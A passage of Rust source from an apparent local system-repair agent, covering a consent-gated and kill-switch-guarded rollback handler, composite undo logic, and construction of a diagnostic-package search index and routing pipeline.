  params: Option<&serde_json::Value>,
  id: serde_json::Value,
  base_dir: &std::path::Path,
) -> JsonRpcResponse {
  let snapshot_name = match params
    .and_then(|p| p.get("snapshot_name"))
    .and_then(|v| v.as_str())
  {
    Some(name) => name.to_string(),
    None => {
      return JsonRpcResponse::error(id, INVALID_PARAMS, "snapshot_name is required for rollback");
    }
  };

  let changed_paths: Vec<String> = params
    .and_then(|p| p.get("changed_paths"))
    .and_then(|v| v.as_array())
    .map(|arr| {
      arr
        .iter()
        .filter_map(|v| v.as_str().map(String::from))
        .collect()
    })
    .unwrap_or_default();

  // ── Consent gate (mirrors handle_minecraft_apply_fix / SEC-CRIT-1) ────
  let consent_token = match params
    .and_then(|p| p.get("consent_token"))
    .and_then(|v| v.as_str())
  {
    Some(t) if !t.is_empty() => t.to_string(),
    _ => {
      return JsonRpcResponse::error(
        id,
        INVALID_PARAMS,
        "consent_token is required for rollback_fix; call request_rollback_consent first",
      );
    }
  };

  // Look up and CONSUME the server-minted token bound to this exact target
  // (snapshot + path set). Constant-time compare + TTL enforced (#193).
  if let Err(msg) = consume_consent_token(
    &rollback_consent_key(&snapshot_name, &changed_paths),
    &consent_token,
  ) {
    warn!(snapshot_name = %snapshot_name, "rollback_fix: consent check failed: {msg}");
    return JsonRpcResponse::error(id, INVALID_PARAMS, msg);
  }

  // ── Kill switch, with an explicit human emergency override ────────────
  // Consent was already consumed above; bind ExecutionGates::ConsentGate::token
  // to the caller's pre-verified token so no ConsentGate bypass exists.
  // `user_confirmed_emergency: true` lets a human force an undo during a halt —
  // it is only honored together with the fresh single-use consent token above.
  let user_confirmed_emergency = params
    .and_then(|p| p.get("user_confirmed_emergency"))
    .and_then(|v| v.as_bool())
    .unwrap_or(false);

  let gates = crate::agent::executor::ExecutionGates::new(
    Some(crate::safety::kill_switch::KillSwitch::new(base_dir)),
    crate::agent::executor::ConsentGate::token(consent_token.clone(), consent_token.clone()),
  );
  let mut emergency_override_used = false;
  match gates.check() {
    Ok(()) => {}
    Err(crate::agent::executor::ExecutorError::KillSwitchEngaged(reason))
      if user_confirmed_emergency =>
    {
      emergency_override_used = true;
      warn!(
          reason = %reason,
          snapshot_name = %snapshot_name,
          "rollback_fix: kill switch engaged but user confirmed emergency undo — proceeding"
      );
    }
    Err(e) => {
      warn!(error = %e, "rollback_fix refused by kill-switch gate");
      return JsonRpcResponse::error(id, INVALID_PARAMS, e.to_string());
    }
  }

  // ── Consent audit log (audit/consent.jsonl, same mechanism as the other
  //    gated paths) — records every rollback with its consent token hash and
  //    target snapshot ─────────────────────────────────────────────────────
  {
    use sha2::{Digest, Sha256};
    let token_hash = format!("{:x}", Sha256::digest(consent_token.as_bytes()));
    let record = serde_json::json!({
        "timestamp": chrono::Utc::now().to_rfc3339(),
        "snapshot_name": snapshot_name,
        "path_count": changed_paths.len(),
        "consent_token_hash": token_hash,
        "user_action": "approved",
        "command": "rollback_fix",
        "emergency_override": emergency_override_used,
    });
    append_audit_record_in(base_dir, "consent.jsonl", &record);
    info!(base_dir = %base_dir.display(), "rollback consent audit record written");
  }

  info!(
      snapshot_name = %snapshot_name,
      path_count = changed_paths.len(),
      "initiating manual rollback"
  );

  match rollback_undo_handle(
    base_dir,
    &snapshot_name,
    &changed_paths,
    user_confirmed_emergency,
  )
  .await
  {
    Ok(report) => JsonRpcResponse::success(
      id,
      serde_json::json!({
          "success": true,
          "snapshot_name": snapshot_name,
          "method": report.method,
          "files_restored": report.files_restored,
          "artifacts_removed": report.artifacts_removed,
          "cleanup_failures": report.cleanup_failures,
          "registry_reverted": report.registry_reverted,
          "snapshot_error": report.snapshot_error,
          "message": "Fix has been undone. Your system was restored to the state before the fix.",
      }),
    ),
    Err(e) => JsonRpcResponse::error(id, e.code, e.message),
  }
}

/// Structured outcome returned by [`rollback_undo_handle`].
struct UndoHandleRollbackReport {
  method: String,
  files_restored: Option<usize>,
  artifacts_removed: Option<usize>,
  cleanup_failures: Vec<String>,
  registry_reverted: usize,
  snapshot_error: Option<String>,
  rollback_steps: usize,
}

/// Typed failure returned by [`rollback_undo_handle`], preserving JSON-RPC
/// error codes (`INVALID_PARAMS` vs `INTERNAL_ERROR`) for manual IPC callers.
struct UndoHandleRollbackError {
  code: i32,
  message: String,
}

/// Execute handle-based rollback across all supported undo handle formats:
/// - `sys:` handles delegated to the privileged system helper,
/// - composite split-transaction handles (unwinding every user-local and `sys:`
///   child segment in reverse order and pruning completed children on partial
///   failure), and
/// - user-local `file_undo` / platform snapshot handles (with rollback step ops
///   and registry undo).
///
/// Shared by manual `rollback_fix` (after consent, kill-switch, and audit gates)
/// and automatic rollback on confirmed post-fix verification failure.
async fn rollback_undo_handle(
  base_dir: &std::path::Path,
  snapshot_name: &str,
  changed_paths: &[String],
  user_confirmed_emergency: bool,
) -> Result<UndoHandleRollbackReport, UndoHandleRollbackError> {
  // Phase 1B: handles created by the privileged helper carry the `sys:` prefix.
  if let Some(sys_handle) = snapshot_name.strip_prefix(crate::agent::helper_ipc::SYS_UNDO_PREFIX) {
    if user_confirmed_emergency {
      return Err(UndoHandleRollbackError {
        code: INVALID_PARAMS,
        message: "Could not undo the fix: emergency kill-switch override is not accepted by the system helper over IPC; disable the kill switch first".to_string(),
      });
    }
    let Some(client) = crate::agent::helper_ipc::HelperClient::system() else {
      return Err(UndoHandleRollbackError {
        code: INTERNAL_ERROR,
        message: "Could not undo the fix: privileged helper is unsupported on this OS".to_string(),
      });
    };
    return match client.rollback_by_handle(sys_handle.to_string()).await {
      Ok(res) => {
        info!(
          snapshot_name = %snapshot_name,
          method = %res.method,
          registry_reverted = res.registry_reverted,
          rollback_steps = res.rollback_steps.len(),
          "system helper rollback completed successfully"
        );
        Ok(UndoHandleRollbackReport {
          method: res.method,
          files_restored: res.files_restored,
          artifacts_removed: res.artifacts_removed,
          cleanup_failures: res.cleanup_failures,
          registry_reverted: res.registry_reverted,
          snapshot_error: res.snapshot_error,
          rollback_steps: res.rollback_steps.len(),
        })
      }
      Err(e) => {
        warn!(snapshot_name = %snapshot_name, error = %e, "system helper rollback failed");
        Err(UndoHandleRollbackError {
          code: INTERNAL_ERROR,
          message: format!("Could not undo the fix: {e}"),
        })
      }
    };
  }

  // Composite split-transaction undo record: unwind EVERY segment handle
  // (both user-local and `sys:` system segments) in reverse order instead of
  // dropping user-profile changes when a mixed fix is undone.
  if let Some(composite) = crate::fix::file_undo::lookup(base_dir, snapshot_name)
    && !composite.child_handles.is_empty()
  {
    if user_confirmed_emergency
      && composite
        .child_handles
        .iter()
        .any(|h| h.starts_with(crate::agent::helper_ipc::SYS_UNDO_PREFIX))
    {
      return Err(UndoHandleRollbackError {
        code: INVALID_PARAMS,
        message: "Could not undo the fix: emergency kill-switch override is not accepted by the system helper over IPC; disable the kill switch first".to_string(),
      });
    }

    let use_system_snapshot = !crate::fix::file_undo::system_snapshots_disabled();
    let helper = crate::agent::helper_ipc::HelperClient::system();
    let mut total_files = 0usize;
    let mut total_artifacts = 0usize;
    let mut total_registry = 0usize;
    let mut total_steps = 0usize;
    let mut failures: Vec<String> = Vec::new();
    let mut remaining_children_rev: Vec<String> = Vec::new();

    for child in composite.child_handles.iter().rev() {
      if let Some(sys_handle) = child.strip_prefix(crate::agent::helper_ipc::SYS_UNDO_PREFIX) {
        match &helper {
          Some(h) => match h.rollback_by_handle(sys_handle.to_string()).await {
            Ok(res) => {
              total_files += res.files_restored.unwrap_or(0);
              total_artifacts += res.artifacts_removed.unwrap_or(0);
              total_registry += res.registry_reverted;
              total_steps += res.rollback_steps.len();
            }
            Err(e) => {
              failures.push(format!("{child}: {e}"));
              remaining_children_rev.push(child.clone());
            }
          },
          None => {
            failures.push(format!("{child}: privileged helper unavailable"));
            remaining_children_rev.push(child.clone());
          }
        }
      } else {
        let child_record = crate::fix::file_undo::lookup(base_dir, child);
        let child_snap_id = child_record
          .as_ref()
          .and_then(|r| r.system_snapshot.clone())
          .unwrap_or_else(|| child.clone());
        let child_fs_paths: Vec<String> = child_record
          .as_ref()
          .map(|r| {
            r.changed_paths
              .iter()
              .filter(|p| !p.starts_with("registry:"))
              .cloned()
              .collect()
          })
          .unwrap_or_default();
        let child_has_backup = child_record
          .as_ref()
          .is_some_and(|r| !r.session_path.is_empty());
        match crate::fix::file_undo::manual_undo_with_steps(
          base_dir,
          child,
          use_system_snapshot,
          || async {
            if child_record.is_some() && child_fs_paths.is_empty() && !child_has_backup {
              return Ok(());
            }
            crate::platform::rollback_snapshot(&child_snap_id, &child_fs_paths)
              .await
              .map_err(|e| e.to_string())
          },
          |steps| async move { crate::agent::jfx_runner::execute_rollback_step_ops(&steps).await },
        )
        .await
        {
          Ok(rep) => {
            total_registry += rep.registry_reverted;
            total_steps += rep.rollback_steps.len();
            if let crate::fix::file_undo::UndoMethod::FileBackup(r) = rep.method {
              total_files += r.files_restored;
              total_artifacts += r.artifacts_removed;
            }
          }
          Err(e) => {
            failures.push(format!("{child}: {e}"));
            remaining_children_rev.push(child.clone());
          }
        }
      }
    }

    if !failures.is_empty() {
      // Persist only the segments that still failed so a subsequent retry
      // does not replay already-consumed child handles.
      remaining_children_rev.reverse();
      if let Err(e) = crate::fix::file_undo::update_composite_children(
        base_dir,
        snapshot_name,
        remaining_children_rev,
      ) {
        warn!(snapshot_name = %snapshot_name, error = %e, "failed to prune succeeded segments from composite undo record");
      }
      return Err(UndoHandleRollbackError {
        code: INTERNAL_ERROR,
        message: format!(
          "Could not undo all segments of the fix: {}",
          failures.join("; ")
        ),
      });
    }

    crate::fix::file_undo::remove_record(base_dir, snapshot_name);
    return Ok(UndoHandleRollbackReport {
      method: "composite_split".to_string(),
      files_restored: Some(total_files),
      artifacts_removed: Some(total_artifacts),
      cleanup_failures: Vec::new(),
      registry_reverted: total_registry,
      snapshot_error: None,
      rollback_steps: total_steps,
    });
  }

  // Standard user-local undo record (file backup + optional system snapshot +
  // registry/rollback steps). Anything without a record falls back to platform
  // snapshot rollback only.
  let use_system_snapshot = !crate::fix::file_undo::system_snapshots_disabled();
  let existing_record = crate::fix::file_undo::lookup(base_dir, snapshot_name);
  let snapshot_id = undo_snapshot_id(base_dir, snapshot_name);
  let raw_paths = existing_record
    .as_ref()
    .filter(|r| !r.changed_paths.is_empty())
    .map(|r| r.changed_paths.as_slice())
    .unwrap_or(changed_paths);
  let fs_paths: Vec<String> = raw_paths
    .iter()
    .filter(|p| !p.starts_with("registry:"))
    .cloned()
    .collect();
  let has_file_backup = existing_record
    .as_ref()
    .is_some_and(|r| !r.session_path.is_empty());
  let undo = crate::fix::file_undo::manual_undo_with_steps(
    base_dir,
    snapshot_name,
    use_system_snapshot,
    || async {
      if existing_record.is_some() && fs_paths.is_empty() && !has_file_backup {
        return Ok(());
      }
      crate::platform::rollback_snapshot(&snapshot_id, &fs_paths)
        .await
        .map_err(|e| e.to_string())
    },
    |steps| async move { crate::agent::jfx_runner::execute_rollback_step_ops(&steps).await },
  )
  .await;
  match undo {
    Ok(report) => {
      let (method, files_restored, artifacts_removed, cleanup_failures) = match &report.method {
        crate::fix::file_undo::UndoMethod::SystemSnapshot => {
          ("system_snapshot", None, None, Vec::new())
        }
        crate::fix::file_undo::UndoMethod::FileBackup(r) => (
          "file_backup",
          Some(r.files_restored),
          Some(r.artifacts_removed),
          r.cleanup_failures.clone(),
        ),
        crate::fix::file_undo::UndoMethod::ActionsOnly => ("actions_only", None, None, Vec::new()),
      };
      info!(
        snapshot_name = %snapshot_name,
        method,
        registry_reverted = report.registry_reverted,
        rollback_steps = report.rollback_steps.len(),
        "rollback completed successfully"
      );
      Ok(UndoHandleRollbackReport {
        method: method.to_string(),
        files_restored,
        artifacts_removed,
        cleanup_failures,
        registry_reverted: report.registry_reverted,
        snapshot_error: report.snapshot_error,
        rollback_steps: report.rollback_steps.len(),
      })
    }
    Err(e) => {
      warn!(snapshot_name = %snapshot_name, error = %e, "rollback failed");
      Err(UndoHandleRollbackError {
        code: INTERNAL_ERROR,
        message: format!("Could not undo the fix: {e}"),
      })
    }
  }
}

/// Locate the directory of committed/cached JFX package manifests to index.
///
/// Resolution order:
/// 1. `JUSTFIXIT_JFX_PACKAGES_DIR` env override (tests / deploy).
/// 2. The runtime package cache (`~/.justfixit/cache/`) if it has been synced.
/// 3. A repo-relative `fixtures/packages` directory (developer machines).
///
/// Returns `None` if no source directory exists, in which case the router runs
/// without a JFX index (falls straight through to the LLM, as before).
fn dev_jfx_packages_dir_override() -> Option<std::path::PathBuf> {
  #[cfg(any(debug_assertions, test, feature = "dev"))]
  {
    if let Ok(dir) = std::env::var("JUSTFIXIT_JFX_PACKAGES_DIR") {
      let path = std::path::PathBuf::from(dir);
      if path.is_dir() {
        return Some(path);
      }
    }
  }
  None
}

fn locate_jfx_packages_dir() -> Option<std::path::PathBuf> {
  if let Some(path) = dev_jfx_packages_dir_override() {
    return Some(path);
  }

  if let Some(home) = dirs::home_dir() {
    let base_dir = home.join(".justfixit");
    let effective_base = match crate::cache::resolve_effective_catalog_base_dir(&base_dir) {
      Ok(dir) => dir,
      Err(e) => {
        warn!(error = %e, "invalid self-hosted catalog configuration; refusing to locate packages");
        return None;
      }
    };
    // ADR-018 Phase 2: prefer the promoted active A/B generation slot's cache;
    // falls back to `<effective_base>/cache` before first signed promotion and fails
    // closed if `generations/state.json` or the active slot is corrupt/symlinked.
    match crate::cache::resolve_active_cache_dir(&effective_base) {
      Ok(cache) if cache.is_dir() => return Some(cache),
      Ok(_) => {}
      Err(e) => {
        warn!(error = %e, "refusing to read cache directory while generation store is invalid");
        return None;
      }
    }
    // When self-hosted catalog mode is active, never fall through to local
    // developer repo fixtures if the namespaced cache is empty/unpopulated.
    if effective_base != base_dir {
      return None;
    }
  }

  // Developer fallback: repo fixtures relative to the crate manifest.
  let fixtures =
    std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../../../fixtures/packages");
  if fixtures.is_dir() {
    return Some(fixtures);
  }

  None
}

/// SRCH-03: Synchronous wrapper around `OllamaEmbedder` that blocks the
/// current thread inside a Tokio `block_in_place` context.
///
/// `build_jfx_rag_provider` is called from a synchronous code path that may
/// execute within a Tokio worker thread. `block_in_place` allows blocking
/// without starving the runtime; `Handle::current().block_on` drives the future
/// to completion. The embedder is only used at index-build time (startup), not
/// on the hot query path.
struct SyncOllamaEmbedder(justfixit_rag::OllamaEmbedder);

impl justfixit_rag::Embedder for SyncOllamaEmbedder {
  fn embed(&self, text: &str) -> justfixit_rag::Result<Vec<f32>> {
    tokio::task::block_in_place(|| tokio::runtime::Handle::current().block_on(self.0.embed(text)))
  }
}

/// Outcome of probing the Ollama embedder and building the JFX index.
struct JfxIndexOutcome {
  /// Corpus to wrap in a provider (already built index on disk; this connection
  /// is one of two; see `build_diagnostic_router` for the second reader).
  corpus: justfixit_rag::CorpusBuilder,
  /// Whether the sqlite-vec tables were populated (semantic stage available).
  vec_available: bool,
  /// The on-disk index path, so a second corpus connection can be opened.
  index_path: std::path::PathBuf,
}

/// SRCH-01/02/03: Build a JFX index and return an outcome describing whether
/// the semantic stage was populated.
///
/// SRCH-03: Probes the Ollama embedder (nomic-embed-text) once at startup.
/// - If reachable: builds FTS5 + sqlite-vec 768-dim vectors; returns
///   `vec_available = true`.
/// - If unreachable: logs a notice and falls back to FTS5-only; returns
///   `vec_available = false`. Agent keeps working offline (T-30-04 mitigation).
///
/// Returns `None` on any unrecoverable failure (no packages, no home dir, index
/// build error) so routing degrades gracefully to the LLM path.
fn build_jfx_index_outcome() -> Option<JfxIndexOutcome> {
  use justfixit_rag::{
    CorpusBuilder, Embedder as _, OllamaEmbedder, build_jfx_index, build_jfx_index_with_embedder,
  };

  let packages_dir = locate_jfx_packages_dir()?;
  let home = dirs::home_dir()?;
  let raw_base = home.join(".justfixit");
  let index_dir = match crate::cache::resolve_effective_catalog_base_dir(&raw_base) {
    Ok(dir) => dir,
    Err(e) => {
      warn!(error = %e, "invalid self-hosted catalog configuration; refusing to build JFX index");
      return None;
    }
  };
  if let Err(e) = ensure_private_dir(&index_dir) {
    warn!(error = %e, "could not create JFX index dir; routing without JFX index");
    return None;
  }

  // ADR-018 Phase 2: when no dev env override is set, consult GenerationStore
  // fail-closed. If a signed generation has been promoted (`active_sequence > 0`),
  // we MUST open its validated pre-built FTS5 `jfx-index.db` directly (failing
  // closed if missing/corrupt/symlinked — NEVER silently downgrading to legacy
  // `~/.justfixit/jfx-index.db`).
  if dev_jfx_packages_dir_override().is_none() {
    match crate::cache::GenerationStore::open(&index_dir) {
      Ok(gen_store) if gen_store.state().active_sequence > 0 => {
        let slot_index = match crate::cache::resolve_active_index_path(&index_dir) {
          Ok(p) => p,
          Err(e) => {
            warn!(error = %e, "promoted A/B active slot index invalid or symlinked; failing closed");
            return None;
          }
        };
        if let Err(e) = justfixit_rag::CorpusBuilder::verify_readonly_integrity(&slot_index) {
          warn!(error = %e, index = %slot_index.display(), "promoted A/B active slot index failed integrity check; failing closed");
          return None;
        }
        match CorpusBuilder::open(&slot_index) {
          Ok(corpus) => {
            info!(
              index = %slot_index.display(),
              slot = %gen_store.active_slot().dir_name(),
              sequence = gen_store.state().active_sequence,
              "opened pre-built A/B active slot JFX index (FTS5-only)"
            );
            return Some(JfxIndexOutcome {
              corpus,
              vec_available: false,
              index_path: slot_index,
            });
          }
          Err(e) => {
            warn!(error = %e, index = %slot_index.display(), "failed to open A/B active slot JFX index; failing closed");
            return None;
          }
        }
      }
      Ok(_) => {}
      Err(e) => {
        warn!(error = %e, "generation store invalid or symlinked; refusing to build JFX index");
        return None;
      }
    }
  }

  let index_path = index_dir.join("jfx-index.db");
  for db_file in [
    index_path.clone(),
    index_dir.join("jfx-index.db-wal"),
    index_dir.join("jfx-index.db-shm"),
  ] {
    if let Ok(meta) = std::fs::symlink_metadata(&db_file)
      && meta.file_type().is_symlink()
    {
      warn!(path = %db_file.display(), "refusing to open symlinked JFX index database file");
      return None;
    }
  }

  // SRCH-03: probe Ollama once; fall back to FTS5-only on any error.
  let sync_emb = SyncOllamaEmbedder(OllamaEmbedder::default_nomic());
  let embedder_ok = sync_emb.embed("probe").is_ok();

  if !embedder_ok {
    info!(
      "Ollama embedder unreachable; semantic search disabled, using FTS5-only (SRCH-03 graceful degradation)"
    );
  }

  let vec_available = if embedder_ok {
    match build_jfx_index_with_embedder(&index_path, &packages_dir, Some(&sync_emb)) {
      Ok(count) => {
        info!(count, index = %index_path.display(), "built JFX index (FTS5 + semantic)");
        true
      }
      Err(e) => {
        warn!(error = %e, "failed to build JFX semantic index; falling back to FTS5-only");
        match build_jfx_index(&index_path, &packages_dir) {
          Ok(count) => info!(count, "built JFX FTS5-only fallback index"),
          Err(e2) => {
            warn!(error = %e2, "failed to build JFX index; routing without it");
            return None;
          }
        }
        false
      }
    }
  } else {
    match build_jfx_index(&index_path, &packages_dir) {
      Ok(count) => info!(count, index = %index_path.display(), "built JFX index (FTS5-only)"),
      Err(e) => {
        warn!(error = %e, "failed to build JFX index; routing without it");
        return None;
      }
    }
    false
  };

  let corpus = match CorpusBuilder::open(&index_path) {
    Ok(c) => c,
    Err(e) => {
      warn!(error = %e, "failed to open JFX index; routing without it");
      return None;
    }
  };
  tighten_private_file_perms(&index_path);
  tighten_private_file_perms(&index_dir.join("jfx-index.db-wal"));
  tighten_private_file_perms(&index_dir.join("jfx-index.db-shm"));

  Some(JfxIndexOutcome {
    corpus,
    vec_available,
    index_path,
  })
}

/// SRCH-04: current CPU architecture, normalized to the labels used in
/// package manifest `arch` sets. Matches the `current_arch()` helper in
/// `cache/package_cache.rs` — reuses `std::env::consts::ARCH` directly.
fn agent_arch() -> &'static str {
  std::env::consts::ARCH
}

/// SRCH-04: current OS version as a dotted string (e.g. "13.4" on macOS 13.4).
///
/// Uses `sysinfo::System::os_version()` which returns the kernel/OS version on
/// all supported platforms. Returns empty string on failure (disables os_version
/// filtering gracefully — unconstrained packages always match).
fn agent_os_version() -> String {
  sysinfo::System::os_version().unwrap_or_default()
}

/// Build a `SqliteRagProvider` from a `JfxIndexOutcome`.
///
/// When `vec_available` is true, constructs a semantic-enabled provider via
/// `with_embedder`; otherwise falls back to the FTS5-only `new` constructor.
/// SRCH-04: always stamps the agent arch + OS version so the provider filters
/// non-matching packages at query time.
fn make_rag_provider(outcome: JfxIndexOutcome) -> crate::routing::SqliteRagProvider {
  use crate::routing::SqliteRagProvider;
  use justfixit_rag::OllamaEmbedder;

  let provider = if outcome.vec_available {
    let embedder = SyncOllamaEmbedder(OllamaEmbedder::default_nomic());
    SqliteRagProvider::with_embedder(outcome.corpus, Box::new(embedder), true)
  } else {
    SqliteRagProvider::new(outcome.corpus)
  };
  // SRCH-04: stamp the agent's arch + OS version for resolution filtering.
  provider.with_agent_platform(agent_arch(), agent_os_version())
}

/// Build a DiagnosticRouter with real backends.
///
/// Stage 0 (RAG): `SqliteRagProvider` over the JFX problem-signature index
///   (SRCH-01/02/03). FTS5 + semantic hybrid when Ollama is up; FTS5-only
///   otherwise. A confident error-code/symptom match returns BEFORE the LLM.
/// Stage 1: `RagSymptomMatcher` — real semantic symptom matcher backed by a
///   second reader on the same index DB (replaces old NoopMatcher, SRCH-03).
/// Stage 2: OllamaInference — real local LLM via Ollama HTTP API
/// Stage 3: CloudRepairApi — real cloud diagnosis via repair-api (if env configured)
///
/// Callers use [`shared_diagnostic_router`]; this builds a fresh one and
/// rebuilds the on-disk JFX index.
fn build_diagnostic_router() -> crate::routing::DiagnosticRouter {
  use crate::routing::traits::CloudDiagnostics;
  use crate::routing::{
    CloudRepairApi, DiagnosticRouter, HybridLocalInference, RagSymptomMatcher, RoutingConfig,
    SqliteRagProvider,
  };
  use justfixit_rag::{CorpusBuilder, OllamaEmbedder};

  // Build the JFX index (once, on disk) and get the outcome.
  let (stage0_rag, stage1_matcher): (
    Option<Box<dyn crate::routing::RagProvider>>,
    Box<dyn crate::routing::traits::SymptomMatcher>,
  ) = match build_jfx_index_outcome() {
    None => (
      None,
      Box::new(crate::routing::rag_provider::FallbackNoopMatcher),
    ),
    Some(outcome) => {
      // Open a second corpus reader on the same on-disk index for Stage 1.
      // SQLite WAL mode allows multiple concurrent readers without contention.
      let stage1_corpus = CorpusBuilder::open(&outcome.index_path).ok();
      let stage1_matcher: Box<dyn crate::routing::traits::SymptomMatcher> = match stage1_corpus {
        None => Box::new(crate::routing::rag_provider::FallbackNoopMatcher),
        Some(corpus2) => {
          let provider2 = if outcome.vec_available {
            let emb2 = SyncOllamaEmbedder(OllamaEmbedder::default_nomic());
            SqliteRagProvider::with_embedder(corpus2, Box::new(emb2), true)
          } else {
            SqliteRagProvider::new(corpus2)
          };
          // SRCH-04: stamp arch + os_version on the Stage 1 provider too.
          let provider2 = provider2.with_agent_platform(agent_arch(), agent_os_version());
          Box::new(RagSymptomMatcher::new(
            std::sync::Arc::new(provider2) as std::sync::Arc<dyn crate::routing::RagProvider>
          ))
        }
      };

      let stage0_provider: Box<dyn crate::routing::RagProvider> =
        Box::new(make_rag_provider(outcome));
      (Some(stage0_provider), stage1_matcher)
    }
  };

  // Stage 2: Hybrid local LLM (embedded verified GGUF when downloaded, else Ollama)
  let local_llm = HybridLocalInference::new();

  // Stage 3: Cloud repair-api (if URL configured in env and local_only is inactive)
  let local_only = crate::privacy::is_local_only_active();
  let cloud: Option<Box<dyn CloudDiagnostics>> = if local_only {
    None
  } else {
    CloudRepairApi::from_env().map(|api| Box::new(api) as Box<dyn CloudDiagnostics>)
  };

  let mut config = RoutingConfig::default();
  if local_only || cloud.is_none() {
    config.cloud_enabled = false;
  }

  DiagnosticRouter::with_rag(
    config,
    stage1_matcher,
    Box::new(local_llm),
    cloud,
    stage0_rag,
  )
}

/// Builds a value once per fingerprint and hands out the same instance until
/// the fingerprint changes.
pub struct BuildOnce<T> {
  slot: std::sync::Mutex<Option<(String, std::sync::Arc<T>)>>,
  builds: std::sync::atomic::AtomicUsize,
}

impl<T> BuildOnce<T> {
  pub const fn new() -> Self {
    Self {
      slot: std::sync::Mutex::new(None),
      builds: std::sync::atomic::AtomicUsize::new(0),
    }
  }

  pub fn get_or_build(&self, fingerprint: &str, build: impl FnOnce() -> T) -> std::sync::Arc<T> {
    let mut slot = self.slot.lock().unwrap_or_else(|e| e.into_inner());
    if let Some((built_for, value)) = slot.as_ref() {
      if built_for == fingerprint {
        return std::sync::Arc::clone(value);
      }
    }
    self
      .builds
      .fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let value = std::sync::Arc::new(build());
    *slot = Some((fingerprint.to_string(), std::sync::Arc::clone(&value)));
    value
  }

  pub fn builds(&self) -> usize {
    self.builds.load(std::sync::atomic::Ordering::Relaxed)
  }
}

static ROUTER: BuildOnce<crate::routing::DiagnosticRouter> = BuildOnce::new();

/// When this agent last built the JFX index (RFC 3339).
static INDEXED_AT: std::sync::Mutex<Option<String>> = std::sync::Mutex::new(None);

/// Identity of the catalog the router was built from: the packages directory
/// plus the size and mtime of `catalog.json` and the saved catalog ETag. A
/// catalog sync changes at least one of them.
fn catalog_fingerprint() -> String {
  let stamp = |path: &std::path::Path| {
    std::fs::metadata(path)
      .ok()
      .map(|m| {
        let mtime = m
          .modified()
          .ok()
          .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
          .map_or(0, |d| d.as_nanos());
        format!("{}:{mtime}", m.len())
      })
      .unwrap_or_else(|| "absent".to_string())
  };
  let packages_dir = locate_jfx_packages_dir();
  let base_dir = dirs::home_dir()
    .and_then(|h| crate::cache::resolve_effective_catalog_base_dir(&h.join(".justfixit")).ok());
  let cache_dir = base_dir.as_ref().map(|b| b.join("cache"));
  let (catalog, index_stamp, etag, gen_stamp) = match (&base_dir, &cache_dir) {
    (Some(base), Some(dir)) => {
      let active_cache = crate::cache::resolve_active_cache_dir(base).ok();
      let active_idx = crate::cache::resolve_active_index_path(base).ok();
      let catalog_stamp = active_cache
        .as_deref()
        .map(|c| stamp(&c.join("catalog.json")))
        .unwrap_or_else(|| "err".to_string());
      let idx_stamp = active_idx
        .as_deref()
        .map(stamp)
        .unwrap_or_else(|| "err".to_string());
      let gen_tag = crate::cache::GenerationStore::open(base)
        .ok()
        .map(|g| {
          format!(
            "{}:{}:{}",
            g.active_slot().dir_name(),
            g.state().active_sequence,
            g.state().rollbacks
          )
        })
        .unwrap_or_else(|| "err".to_string());
      (
        catalog_stamp,
        idx_stamp,
        std::fs::read_to_string(dir.join("catalog.etag")).unwrap_or_default(),
        gen_tag,
      )
    }
    _ => (
      "absent".to_string(),
      "absent".to_string(),
      String::new(),
      "none".to_string(),
    ),
  };
  format!(
    "{}|{catalog}|{index_stamp}|{}|{gen_stamp}|local_only={}",
    packages_dir
      .map(|p| p.display().to_string())
      .unwrap_or_default(),
    etag.trim(),
    crate::privacy::is_local_only_active(),
  )
}

/// The production router, built (with its JFX index) once and rebuilt only
/// when the catalog changes — not per IPC call.
pub(crate) fn shared_diagnostic_router() -> std::sync::Arc<crate::routing::DiagnosticRouter> {
  ROUTER.get_or_build(&catalog_fingerprint(), || {
    let router = build_diagnostic_router();
    if let Ok(mut at) = INDEXED_AT.lock() {
      *at = Some(chrono::Utc::now().to_rfc3339());
    }
    info!(
      builds = ROUTER.builds(),
      "diagnostic router and JFX index built"
    );
    router
  })
}

/// What the agent knows: catalog and index state, loaded diagnostic packages,
/// and the last scan's log classification.
pub fn knowledge_status() -> serde_json::Value {
  knowledge_status_in(dirs::home_dir().map(|h| h.join(".justfixit")).as_deref())
}

/// [`knowledge_status`] for an explicit agent data dir.
pub fn knowledge_status_in(base_dir: Option<&std::path::Path>) -> serde_json::Value {
  use crate::scanner::jfx_scanner;

  let effective_base =
    base_dir.and_then(|dir| crate::cache::resolve_effective_catalog_base_dir(dir).ok());
  let cache = effective_base
    .as_deref()
    .and_then(|dir| crate::cache::PackageCache::open_active(dir).ok());
  let cached_packages = cache
    .as_ref()
    .and_then(|c| c.list_cached().ok())
    .map_or(0, |list| list.len());
  let catalog_version = cache
    .as_ref()
    .map(|c| c.catalog())
    .filter(|catalog| !catalog.packages.is_empty())
    .map(|catalog| catalog.updated_at.clone());

  let index_path = effective_base
    .as_deref()
    .and_then(|dir| crate::cache::resolve_active_index_path(dir).ok());
  let index_rows = index_path
    .as_deref()
    .filter(|p| p.is_file())
    .and_then(|p| justfixit_rag::CorpusBuilder::open(p).ok())
    .and_then(|corpus| corpus.corpus_stats().ok())
    .map_or(0, |stats| stats.signatures);
  let indexed_at = INDEXED_AT
    .lock()
    .ok()
    .and_then(|at| at.clone())
    .or_else(|| {
      let modified = std::fs::metadata(index_path.as_deref()?)
        .ok()?
        .modified()
        .ok()?;
      Some(chrono::DateTime::<chrono::Utc>::from(modified).to_rfc3339())
    });

  let diagnostics: Vec<serde_json::Value> =
    jfx_scanner::all_packages(&jfx_scanner::diagnostics_dir())
      .iter()
      .map(|pkg| {
        serde_json::json!({
            "id": pkg.id,
            "title": jfx_scanner::display_title(pkg),
            "source": pkg.origin.as_str(),
            "signed": pkg.origin == jfx_scanner::PackageOrigin::Disk,
            "kind": if jfx_scanner::is_log_package(pkg) { "log" } else { "standard" },
            "severity": pkg.severity.level,
        })
      })
      .collect();

  let signature_packs = {
    let ring = crate::scanner::resolve_device_ring_fail_closed();
    let trusted_keys = crate::cache::resolve_all_trusted_jfx_keys();
    crate::scanner::signature_pack_status_summary(base_dir, ring, &trusted_keys)
  };

  serde_json::json!({
      "agent_version": env!("CARGO_PKG_VERSION"),
      "catalog": {
          "version": catalog_version,
          "cached_packages": cached_packages,
          "index_rows": index_rows,
          "indexed_at": indexed_at,
      },
      "diagnostics": diagnostics,
      "disk_diagnostics_enabled": jfx_scanner::disk_diagnostics_enabled(),
      "signature_packs": signature_packs,
